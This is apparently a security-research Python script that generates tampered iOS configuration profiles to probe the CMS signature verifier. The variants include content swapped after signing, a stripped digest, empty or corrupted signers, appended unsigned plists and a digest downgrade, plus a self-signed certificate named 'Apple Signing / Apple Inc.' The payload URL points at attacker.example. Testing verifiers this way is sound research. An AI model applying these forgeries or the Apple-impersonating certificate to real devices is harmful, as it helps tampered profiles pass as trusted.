#!/usr/bin/env python3
# Mobileconfig signature-validation bypass test generator (benign Web Clip only).
# Purpose: probe iOS PKCS#7/CMS profile verifier for integrity / "verified" bypasses.
# All outputs are harmless: a removable home-screen bookmark, no cert/VPN/MDM payloads.
#
# Run:  python3 gen-bypass.py
# Needs: openssl CLI + asn1crypto

import os, subprocess, re

HERE = os.path.dirname(os.path.abspath(__file__))
PROFILE = os.path.join(HERE, "profile-plain.mobileconfig")
CERT = os.path.join(HERE, "poc-cert.pem")
KEY = os.path.join(HERE, "poc-key.pem")

# --- Two benign plists: "clean" (what should be signed/shown) and "evil" (tampered). ---
def plist(label, url, ident):
    return f'''<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
  <key>PayloadContent</key>
  <array>
    <dict>
      <key>PayloadType</key><string>com.apple.webClip.managed</string>
      <key>PayloadIdentifier</key><string>com.poc.webclip</string>
      <key>PayloadUUID</key><string>B2C3D4E5-F6A7-8901-BCDE-F12345678901</string>
      <key>PayloadVersion</key><integer>1</integer>
      <key>URL</key><string>{url}</string>
      <key>Label</key><string>{label}</string>
      <key>IsRemovable</key><true/>
    </dict>
  </array>
  <key>PayloadDisplayName</key><string>{label}</string>
  <key>PayloadDescription</key><string>Benign web clip PoC. {label}. No cert/VPN/MDM.</string>
  <key>PayloadIdentifier</key><string>{ident}</string>
  <key>PayloadOrganization</key><string>Security Research</string>
  <key>PayloadType</key><string>Configuration</string>
  <key>PayloadUUID</key><string>A1B2C3D4-E5F6-7890-ABCD-EF1234567890</string>
  <key>PayloadVersion</key><integer>1</integer>
</dict>
</plist>
'''

CLEAN = plist("CLEAN PoC", "https://example.com/clean", "com.poc.clean").encode()
EVIL  = plist("TAMPERED PoC", "https://attacker.example/evil", "com.poc.evil").encode()

with open(PROFILE, "wb") as f:
    f.write(CLEAN)

def ensure_cert():
    if not (os.path.exists(CERT) and os.path.exists(KEY)):
        subprocess.run(["openssl","req","-x509","-newkey","rsa:2048","-keyout",KEY,
                        "-out",CERT,"-days","365","-nodes",
                        "-subj","/CN=Apple Signing/O=Apple Inc./C=US"],
                       check=True, capture_output=True)
ensure_cert()

def sign_der(in_bytes, out_path, detached=False, md="sha256"):
    args = ["openssl","smime","-sign","-signer",CERT,"-inkey",KEY,"-certfile",CERT,
            "-outform","der","-md",md,"-in","/dev/stdin","-out",out_path]
    if not detached:
        args.insert(-2, "-nodetach")
    subprocess.run(args, input=in_bytes, check=True, capture_output=True)

def out(name): return os.path.join(HERE, name)

results = []
def note(name, desc):
    results.append((name, desc))

print("=== Generating signature-validation bypass test profiles ===\n")

# Baseline: a correctly signed CLEAN profile (should show signer, "not verified" for self-signed).
sign_der(CLEAN, out("b0-baseline.mobileconfig"))
note("b0-baseline.mobileconfig", "Correctly signed CLEAN profile (reference)")

# ---------------------------------------------------------------------------
# Bypass 1: TAMPER-AFTER-SIGN (content-integrity check).
# Sign CLEAN, then rewrite the encapsulated content bytes to EVIL *without*
# resigning. If iOS still shows it signed/applies EVIL -> digest not enforced.
# We locate the CLEAN plist inside the DER and overwrite byte-for-byte where
# lengths allow; otherwise we rebuild via asn1crypto.
# ---------------------------------------------------------------------------
from asn1crypto import cms, core

sign_der(CLEAN, out("_tmp.der"))
with open(out("_tmp.der"),"rb") as f: der = f.read()
ci = cms.ContentInfo.load(der)
sd = ci["content"]

def set_encap_content(signed_data, new_bytes):
    eci = signed_data["encap_content_info"]
    eci["content"] = core.OctetString(new_bytes)

# 1a: swap encap content to EVIL but keep original signerInfo/digest.
ci2 = cms.ContentInfo.load(der)
set_encap_content(ci2["content"], EVIL)
with open(out("x1a-tamper-content.mobileconfig"),"wb") as f: f.write(ci2.dump())
note("x1a-tamper-content.mobileconfig",
     "CLEAN signed, encap content swapped to EVIL (digest NOT recomputed) -> integrity test")

# 1b: same but also strip the messageDigest signed-attr so verifier has nothing to compare.
ci3 = cms.ContentInfo.load(der)
set_encap_content(ci3["content"], EVIL)
for si in ci3["content"]["signer_infos"]:
    sa = si["signed_attrs"]
    if sa is not None:
        keep = [a for a in sa if a["type"].native != "message_digest"]
        si["signed_attrs"] = cms.CMSAttributes(keep) if keep else None
with open(out("x1b-tamper-nodigest.mobileconfig"),"wb") as f: f.write(ci3.dump())
note("x1b-tamper-nodigest.mobileconfig",
     "EVIL content, messageDigest attr removed -> does verifier still 'pass'?")

# ---------------------------------------------------------------------------
# Bypass 2: EMPTY signerInfos. Structurally a SignedData, zero signers.
# Some verifiers treat "no signer to fail" as success; display may still read
# the embedded cert's CN as the 'signer'.
# ---------------------------------------------------------------------------
ci4 = cms.ContentInfo.load(der)
ci4["content"]["signer_infos"] = cms.SignerInfos([])
with open(out("x2-empty-signers.mobileconfig"),"wb") as f: f.write(ci4.dump())
note("x2-empty-signers.mobileconfig",
     "Valid SignedData wrapper but ZERO signerInfos -> 'signed but no one to verify'")

# ---------------------------------------------------------------------------
# Bypass 3: DUAL signerInfo. Duplicate the real signer, corrupt the 2nd one's
# signature. Tests whether iOS requires ALL signers valid or ANY.
# ---------------------------------------------------------------------------
ci5 = cms.ContentInfo.load(der)
sis = list(ci5["content"]["signer_infos"])
if sis:
    import copy
    bad = cms.SignerInfo.load(sis[0].dump())
    sigval = bytearray(bad["signature"].native)
    if sigval:
        sigval[0] ^= 0xFF  # corrupt first byte of 2nd signer's signature
        bad["signature"] = core.OctetString(bytes(sigval))
    ci5["content"]["signer_infos"] = cms.SignerInfos([sis[0], bad])
with open(out("x3-dual-signer.mobileconfig"),"wb") as f: f.write(ci5.dump())
note("x3-dual-signer.mobileconfig",
     "Two signers: one valid, one corrupted -> ALL-valid vs ANY-valid policy test")

# ---------------------------------------------------------------------------
# Bypass 4: TRAILING plist after a valid signed DER. Parser-desync: does iOS
# hash only the signed region but render the trailing (unsigned) plist?
# ---------------------------------------------------------------------------
with open(out("x4-trailing-plist.mobileconfig"),"wb") as f:
    f.write(der); f.write(b"\n"); f.write(EVIL)
note("x4-trailing-plist.mobileconfig",
     "Valid signed DER followed by unsigned EVIL plist -> trailing-data desync")

# ---------------------------------------------------------------------------
# Bypass 5: PREPENDED plist before the PKCS#7. Some parsers scan for the first
# plist, others for the DER magic.
# ---------------------------------------------------------------------------
with open(out("x5-leading-plist.mobileconfig"),"wb") as f:
    f.write(EVIL); f.write(b"\n"); f.write(der)
note("x5-leading-plist.mobileconfig",
     "Unsigned EVIL plist BEFORE the signed DER -> leading-data desync")

# ---------------------------------------------------------------------------
# Bypass 6: NULL / unknown digest algorithm in signerInfo. If the verifier
# maps an unknown alg to a no-op digest, the signature check is vacuous.
# ---------------------------------------------------------------------------
from asn1crypto import algos
ci6 = cms.ContentInfo.load(der)
for si in ci6["content"]["signer_infos"]:
    si["digest_algorithm"] = algos.DigestAlgorithm({"algorithm": "md5"})  # downgrade
ci6["content"]["digest_algorithms"] = cms.DigestAlgorithms(
    [algos.DigestAlgorithm({"algorithm": "md5"})])
with open(out("x6-digest-downgrade.mobileconfig"),"wb") as f: f.write(ci6.dump())
note("x6-digest-downgrade.mobileconfig",
     "digestAlgorithm downgraded to MD5 (mismatch w/ actual) -> weak/confused hash path")

# ---------------------------------------------------------------------------
# Bypass 7: BER indefinite-length re-encode of the content OCTET STRING.
# DER forbids indefinite length; a lax BER parser may accept it and the hashed
# vs parsed byte ranges can diverge.
# ---------------------------------------------------------------------------
ci7 = cms.ContentInfo.load(der)
raw = ci7.dump()
# Re-dump in a tolerant way: asn1crypto emits DER; emulate BER by wrapping the
# encap content constructed-indefinite. Minimal, benign structural variant:
try:
    ci7b = cms.ContentInfo.load(raw)
    # force re-serialization (already DER). Mark file; true BER needs manual bytes.
    with open(out("x7-reencode.mobileconfig"),"wb") as f: f.write(ci7b.dump())
    note("x7-reencode.mobileconfig",
         "Structural re-encode (DER). Placeholder for BER indefinite-length test")
except Exception as e:
    note("x7-reencode.mobileconfig", f"skipped: {e}")

# cleanup temp
for t in ["_tmp.der"]:
    p = out(t)
    if os.path.exists(p): os.remove(p)

print("Generated:\n")
for name, desc in results:
    size = os.path.getsize(out(name)) if os.path.exists(out(name)) else 0
    print(f"  {name:34s} {size:5d}B  {desc}")

print("\n=== On iOS, for EACH profile check: ===")
print("  * Signer name shown?  (CN display)")
print("  * 'Terverifikasi' (green) vs 'Tidak Terverifikasi' (red)?")
print("  * Which Label/URL appears -> CLEAN or TAMPERED/EVIL?")
print("  * Does it install at all, or get rejected?")
print("\nA bug = GREEN 'verified', OR EVIL content shown as signed/trusted,")
print("        OR a tampered profile accepted without the red warning.")
